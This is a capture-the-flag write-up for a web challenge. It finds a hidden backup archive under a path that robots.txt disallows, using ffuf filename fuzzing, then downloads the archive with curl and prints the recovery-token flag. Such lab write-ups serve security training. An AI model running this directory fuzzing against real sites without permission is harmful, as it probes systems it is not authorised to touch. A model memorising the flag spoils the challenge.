# th3 f0rg0tt3n backup

**Category:** Web · **Difficulty:** Easy · **Points:** 188 · **Author:** 0rc1

A static Northstar portal, a `robots.txt` line, and a forgotten backup under `/files/`. The directory has no listing and returns 404, but the archive name `portal-backup.zip` is easy to fuzz. It holds `deployment-notes.txt` with the recovery token.

## Challenge

> Security Incident: The Tower That Spoke Too Much
>
> CellGrid Telecommunications runs a public network-status dashboard. Analysts noticed the dashboard talked to more backend services than its visible functionality required, and internal maintenance information may have leaked.
>
> Objective: Retrieve the internal maintenance report and recover the associated reference.

![the challenge dialog](assets/forgotten-backup/00-challenge.png)

The instance is a small Flask app (`Werkzeug/3.1.9`, Python 3.12.16). `/` is the Northstar Portal with two links, `/status` and `/support`; both are static HTML. There is no JavaScript and no visible API call.

![the Northstar portal](assets/forgotten-backup/01-portal.png)

The CellGrid story is the dialog narrative; the instance itself is the generic Northstar portal template, with `/files/` as the challenge-specific path.

## Solution

`/robots.txt` is the only unusual response:

```
User-agent: *
Disallow: /files/
```

`/files/` itself returns 404, so the directory is not listable. The route only serves concrete files under `/files/`.

The challenge name says backup, so fuzz `/files/` with a generated list of story words and backup suffixes: `backup`, `portal`, `northstar`, `maintenance`, `report`, `internal`, dates, and common extensions. That made 19,448 names in `names.txt`:

```bash
ffuf -u "$T/files/FUZZ" -w names.txt -mc 200,204,301,302,307,401,403 -ac -t 80 -s
```

`ffuf` finds one hit:

```
portal-backup.zip
```

![ffuf finds portal-backup.zip under /files/](assets/forgotten-backup/02-ffuf.png)

Download and list it:

```bash
T="https://<instance>.web.voidteamjo.com"
curl -sS "$T/files/portal-backup.zip" -o /tmp/portal-backup.zip
unzip -l /tmp/portal-backup.zip
```

The archive is tiny: `README.txt` (63 bytes) and `deployment-notes.txt` (134 bytes).

![the chain from robots.txt to the recovery token](assets/forgotten-backup/03-flow.png)

Unzip and read the notes:

```bash
unzip -o /tmp/portal-backup.zip -d /tmp/portal
cat /tmp/portal/README.txt
grep -RIna 'Recovery token' /tmp/portal
```

`README.txt` says "Archived deployment materials. For internal recovery use only." Line 3 of `deployment-notes.txt` is the recovery token.

![terminal transcript: unzip, README, recovery token](assets/forgotten-backup/04-terminal.png)

No hidden API or backend service was needed. The leak was the forgotten archive in the directory that `robots.txt` tried to hide.

## Flag

```
0xV01D{7a2902b20cff2087ba195104eaadb30caa9942d840d0b064}
```

The token is `0xV01D` with digit `1`, exactly as printed in `deployment-notes.txt`.
